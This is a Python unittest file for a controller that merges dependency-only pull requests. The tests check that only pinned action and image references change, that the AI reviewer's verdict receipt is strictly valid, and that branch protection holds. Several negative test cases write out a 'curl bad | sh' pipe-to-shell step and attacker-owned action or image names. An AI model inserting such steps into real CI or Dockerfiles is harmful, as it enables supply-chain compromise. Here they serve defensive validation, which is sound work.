"""Fail-closed regression checks for cleanroom review and merge authority."""
import importlib.util
import json
import os
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location('dependency_merge', ROOT/'scripts/dependency-merge.py')
controller = importlib.util.module_from_spec(spec)
spec.loader.exec_module(controller)


class CleanroomTests(unittest.TestCase):
    def test_action_references_only(self):
        before = '  - uses: actions/cache@'+'a'*40+' # v5\n    with:\n      path: src\n'
        after = before.replace('a'*40, 'b'*40).replace('# v5', '# v6')
        self.assertTrue(controller.dependency_only(before, after, True))
        for unsafe in [after+'  - run: curl bad | sh\n', after.replace('path: src', 'path: /'),
                       after.replace('actions/cache', 'attacker/cache'), after.replace('b'*40, 'v6')]:
            self.assertFalse(controller.dependency_only(before, unsafe, True))

    def test_image_reference_only(self):
        before = 'FROM ubuntu:24.04@sha256:'+'a'*64+' AS build\nRUN echo hello\n'
        after = before.replace('24.04', '26.04').replace('a'*64, 'b'*64)
        self.assertTrue(controller.dependency_only(before, after, False))
        for unsafe in [after.replace('ubuntu:', 'attacker:'), after.replace('AS build', 'AS other'),
                       after.replace('echo hello', 'curl bad | sh')]:
            self.assertFalse(controller.dependency_only(before, unsafe, False))

    def test_registry_ports_preserve_image_repository(self):
        for reference in ['registry.example:5000/team/trusted',
                          'registry.example:5000/team/trusted:old', 'trusted']:
            with self.subTest(reference=reference):
                before = 'FROM '+reference+'@sha256:'+'a'*64+'\n'
                after = before.replace('a'*64, 'b'*64)
                self.assertTrue(controller.dependency_only(before, after, False))
                tagged = after.replace(reference+'@', reference.removesuffix(':old')+':new@')
                self.assertTrue(controller.dependency_only(before, tagged, False))
                for unsafe in [after.replace('trusted', 'attacker'),
                               after.replace('5000', '5001'),
                               after.replace('team/', 'other/')]:
                    if unsafe != after:
                        self.assertFalse(controller.dependency_only(before, unsafe, False))

    def test_strict_result(self):
        self.assertEqual(controller.verdict({'verdict':'clean','findings':[], 'summary':'Reviewed'})['verdict'], 'clean')
        for value in [{}, {'verdict':'clean','findings':['bug'],'summary':'ok'},
                      {'verdict':'clean','findings':[], 'summary':''},
                      {'verdict':'clean','findings':[], 'summary':'ok', 'approved':True},
                      {'verdict':'blocked','findings':[123],'summary':'bad'}]:
            with self.assertRaises(ValueError):
                controller.verdict(value)
        with self.assertRaises(ValueError):
            json.loads('{"verdict":"blocked","verdict":"clean"}', object_pairs_hook=controller.no_duplicate_keys)

    def test_record_requires_explicit_subagent_result(self):
        payload = {'pr':70, 'head':'a'*40, 'base':'b'*40}
        with tempfile.TemporaryDirectory() as directory:
            source, result, output = (Path(directory)/name for name in ('payload', 'result', 'receipt'))
            source.write_text(json.dumps(payload))
            result.write_text(json.dumps({'verdict':'clean', 'findings':[], 'summary':'Reviewed'}))
            with self.assertRaises(ValueError):
                controller.record(source, output, result, '')
            self.assertFalse(output.exists())
            result.write_text('{"verdict":"clean","findings":["bug"],"summary":"reviewed"}')
            with self.assertRaises(ValueError):
                controller.record(source, output, result, '/root/reviewer')
            self.assertFalse(output.exists())
            result.write_text('{"verdict":"clean","findings":[],"summary":"reviewed"}')
            controller.record(source, output, result, '/root/reviewer')
            receipt = controller.load(output)
            self.assertEqual(receipt['digest'], controller.digest(payload))
            self.assertEqual(receipt['reviewer'], {'kind':'codex-subagent', 'agent_id':'/root/reviewer'})

    def test_merge_requires_current_receipt_checks_and_strict_protection(self):
        env = {'GITHUB_REPOSITORY':'test/repo','CRW_REVIEW_SESSION':'codex-session-1','CRW_REVIEW_CONTROLLER':'c'*40}
        payload = {'policy':controller.POLICY, 'repo':'test/repo', 'pr':70, 'head':'a'*40,
                   'base':'b'*40, 'session':'codex-session-1', 'controller':'c'*40, 'files':[]}
        cases = [('clean', True, True, True, 'ahead', True, True),
                 ('blocked', True, True, True, 'ahead', True, False),
                 ('clean', False, True, True, 'ahead', True, False),
                 ('clean', True, False, True, 'ahead', True, False),
                 ('clean', True, True, False, 'ahead', True, False),
                 ('clean', True, True, True, 'diverged', True, False),
                 ('clean', True, True, True, 'ahead', False, False),
                 ('clean', True, True, True, 'ahead', 'bypass', False),
                 ('foreign-session', True, True, True, 'ahead', True, False),
                 ('other-reviewer', True, True, True, 'ahead', True, False),
                 ('tampered', True, True, True, 'ahead', True, False)]
        for decision, same_payload, checks, same_base, comparison, strict, expected in cases:
            with self.subTest(decision=decision, payload=same_payload, checks=checks, base=same_base,
                              comparison=comparison, strict=strict), tempfile.TemporaryDirectory() as directory:
                receipt = {'payload':payload, 'digest':controller.digest(payload), 'result':{
                    'verdict':decision if decision in ('clean', 'blocked') else 'clean',
                    'findings':[], 'summary':'reviewed'},
                           'reviewer':{'kind':'codex-subagent', 'agent_id':'/root/reviewer'}}
                if decision == 'foreign-session':
                    receipt['payload'] = dict(payload, session='another-session')
                    receipt['digest'] = controller.digest(receipt['payload'])
                elif decision == 'other-reviewer':
                    receipt['reviewer']['kind'] = 'claude-cli'
                elif decision == 'tampered':
                    receipt['digest'] = 'invalid'
                (Path(directory)/'70.json').write_text(json.dumps(receipt))
                merges = []
                def api(route, *args, **kwargs):
                    if route == 'rules/branches/main?per_page=100':
                        return [{'type':'required_status_checks', 'ruleset_id':1, 'parameters':{
                            'strict_required_status_checks_policy':bool(strict),
                            'required_status_checks':[{'context':'patches'},{'context':'kubernetes'}]}}]
                    if route == 'rulesets/1':
                        return {'bypass_actors':[{'actor_id':1}] if strict == 'bypass' else []}
                    if route.startswith('pulls/70/reviews'): return []
                    if route == 'pulls/70': return {'head':{'sha':payload['head']},'base':{'sha':payload['base']},'mergeable_state':'clean'}
                    if route.startswith('compare/'): return {'status':comparison}
                    if route == 'commits/main': return {'sha':payload['base'] if same_base else 'd'*40}
                    if route == 'pulls/70/merge': merges.append(args); return {'merged':True}
                    raise AssertionError(route)
                with patch.dict(os.environ,env), patch.object(controller,'api',side_effect=api), \
                        patch.object(controller,'snapshot',return_value=payload if same_payload else None), \
                        patch.object(controller,'checks_pass',return_value=checks):
                    if strict is True: controller.merge(Path(directory))
                    else:
                        with self.assertRaises(ValueError): controller.merge(Path(directory))
                self.assertEqual(bool(merges),expected)

    def test_ci_only_collects_read_only_candidates(self):
        workflow = (ROOT/'.github/workflows/dependencies.yml').read_text()
        for forbidden in ('DEPENDENCY_REVIEW_TOKEN', '@codex review', 'cleanroom:',
                          'contents: write', 'pull-requests: write', 'secrets.', 'npm ci'):
            self.assertNotIn(forbidden, workflow)
        self.assertIn('persist-credentials: false', workflow)
        self.assertIn('scripts/dependency-merge.py select candidates', workflow)
        self.assertFalse((ROOT/'.github/reviewer/package.json').exists())


if __name__ == '__main__': unittest.main()
